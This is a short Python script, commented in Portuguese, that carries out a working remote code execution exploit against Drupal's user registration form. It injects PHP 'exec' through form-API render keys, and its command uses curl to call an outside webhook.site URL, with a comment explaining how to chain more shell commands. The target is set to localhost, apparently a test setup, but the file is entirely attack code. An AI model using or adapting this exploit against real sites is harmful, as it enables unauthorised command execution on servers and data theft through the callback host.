import requests


def drupal_shell(url):

    # Comando a executar. exec do PHP roda via /bin/sh -c, entao encadeia
    # com ; && | normalmente (mas so' a ultima linha da saida e' retornada).
    cmd = 'curl https://webhook.site/e5ba363a-bda5-461d-ba24-514a86029a42/drupal'

    shell_url = (
        f"{url}/user/register?element_parents=account/mail/%23value"
        "&ajax_form=1&_wrapper_format=drupal_ajax"
    )
    data = {
        "form_id": "user_register_form",
        "_drupal_ajax": "1",
        "mail[#post_render][]": "exec",
        "mail[#type]": "markup",
        "mail[#markup]": cmd,
    }

    try:
        print(f"Sending POST request to {shell_url}...")
        shell_response = requests.post(shell_url, data=data)
        print(f"HTTP {shell_response.status_code}")
        out = shell_response.json()[0]["data"]
        print(out.split("<span")[0].strip())
    except requests.exceptions.RequestException as e:
        print(f"Exception occurred: {e}")
        print(f"Failed to connect to {url}.")


drupal_shell('http://127.0.0.1:8080')
